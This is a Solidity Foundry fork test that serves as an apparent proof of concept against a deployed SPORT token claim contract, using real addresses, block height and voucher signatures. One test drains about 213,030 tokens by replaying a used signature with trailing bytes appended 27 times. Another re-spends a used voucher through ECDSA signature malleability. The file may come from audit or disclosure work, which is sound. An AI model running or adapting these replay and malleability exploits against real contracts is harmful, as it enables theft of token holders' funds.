// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;
import {Test} from "forge-std/Test.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); }
interface ISportClaim {
    function claim(address token, uint256 amount, uint256 deadline, bytes calldata sig) external;
    function verify(address token, uint256 amount, uint256 deadline, bytes calldata sig) external view returns (bool);
    function usedSig(bytes calldata sig) external view returns (bool);
    function verifyAddress() external view returns (address);
}

contract LympoFreshFork is Test {
    address constant SPORT = 0x503836c8c3A453c57f58CC99B070F2E78Ec14fC0;
    address constant CLAIM = 0xD3d45c8cD27eBD7c7A6dFf85D49b448593EafE9a;
    address constant TOP = 0x611909B813359e3FAcC833812559E07dF37E418F;
    address constant POCH = 0x11964417163431cb3E4cc4D73C9B5EF3ADbdeE6a;
    address constant ATT = address(0xBEEF);
    uint256 constant TOP_AMOUNT = 7890000000000000000000;
    uint256 constant TOP_DEADLINE = 1442397427550;
    uint256 constant TOP_R = 0xb42f3bc3ec45c0cc92b99c37c37ab0ea5e7338d08f415dd9f5edda9177bfb6c7;
    uint256 constant TOP_S = 0x1e4b828bacd4c10f76d3ec222895dc6ed708d71e7489633fc0565c58009771bd;
    uint256 constant AMOUNT = 68000000000000000000;
    uint256 constant DEADLINE = 0x8a9b4358482;
    uint256 constant R = 0x41d2727f49751994eaea695997d301e43add29f629404861d70bc369d8baea01;
    uint256 constant S = 0x581774c43a01e9ebccc1feb7aab14e29c0034434c14d54f3f199c9f05382e0a2;
    uint256 constant N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    function sig28(uint256 r, uint256 s) internal pure returns (bytes memory) {
        return abi.encode(uint256(28), r, s);
    }
    function sig27(uint256 r, uint256 s) internal pure returns (bytes memory) {
        return abi.encode(uint256(27), r, s);
    }

    function test_01_fresh_pin_state() public {
        emit log_named_uint("block.number", block.number);
        assertEq(block.number, 99925600);
        assertEq(ISportClaim(CLAIM).verifyAddress(), 0x57765e6916408c2AC49ff84a8fb53d8c48738091);
        emit log_named_uint("claim SPORT balance", IERC20(SPORT).balanceOf(CLAIM));
        assertEq(IERC20(SPORT).balanceOf(CLAIM), 213548461256456000000000);
    }

    function test_02_attacker_cannot_claim_any_voucher() public {
        bytes memory ext = abi.encodePacked(sig28(TOP_R, TOP_S), uint256(1));
        vm.prank(ATT);
        assertFalse(ISportClaim(CLAIM).verify(SPORT, TOP_AMOUNT, TOP_DEADLINE, ext));
        vm.prank(ATT);
        vm.expectRevert(bytes("invalid signature"));
        ISportClaim(CLAIM).claim(SPORT, TOP_AMOUNT, TOP_DEADLINE, ext);
        vm.prank(ATT);
        assertFalse(ISportClaim(CLAIM).verify(SPORT, AMOUNT, DEADLINE, sig27(R, N - S)));
    }

    function test_03_top_claimant_trailing_replay_drains() public {
        bytes memory base = sig28(TOP_R, TOP_S);
        assertTrue(ISportClaim(CLAIM).usedSig(base));
        uint256 beforeBal = IERC20(SPORT).balanceOf(TOP);
        uint256 claimBefore = IERC20(SPORT).balanceOf(CLAIM);
        uint256 g0 = gasleft();
        for (uint256 i = 1; i <= 27; i++) {
            bytes memory ext = abi.encodePacked(base, uint256(i));
            vm.prank(TOP);
            ISportClaim(CLAIM).claim(SPORT, TOP_AMOUNT, TOP_DEADLINE, ext);
        }
        uint256 gasUsed = g0 - gasleft();
        emit log_named_uint("approx gas for 27 claims", gasUsed);
        assertEq(IERC20(SPORT).balanceOf(TOP) - beforeBal, 213030000000000000000000);
        assertEq(IERC20(SPORT).balanceOf(CLAIM), 518461256456000000000);
        assertEq(claimBefore - IERC20(SPORT).balanceOf(CLAIM), 213030000000000000000000);
        // 28th replay of same voucher amount reverts (insufficient balance)
        bytes memory ext28 = abi.encodePacked(base, uint256(28));
        vm.prank(TOP);
        vm.expectRevert();
        ISportClaim(CLAIM).claim(SPORT, TOP_AMOUNT, TOP_DEADLINE, ext28);
    }

    function test_04_malleated_68_token_voucher() public {
        bytes memory orig = sig28(R, S);
        bytes memory mall = sig27(R, N - S);
        assertTrue(ISportClaim(CLAIM).usedSig(orig));
        assertFalse(ISportClaim(CLAIM).usedSig(mall));
        uint256 beforeBal = IERC20(SPORT).balanceOf(POCH);
        vm.prank(POCH);
        vm.expectRevert(bytes("signature already used"));
        ISportClaim(CLAIM).claim(SPORT, AMOUNT, DEADLINE, orig);
        vm.prank(POCH);
        ISportClaim(CLAIM).claim(SPORT, AMOUNT, DEADLINE, mall);
        assertEq(IERC20(SPORT).balanceOf(POCH) - beforeBal, AMOUNT);
        assertTrue(ISportClaim(CLAIM).usedSig(mall));
    }
}
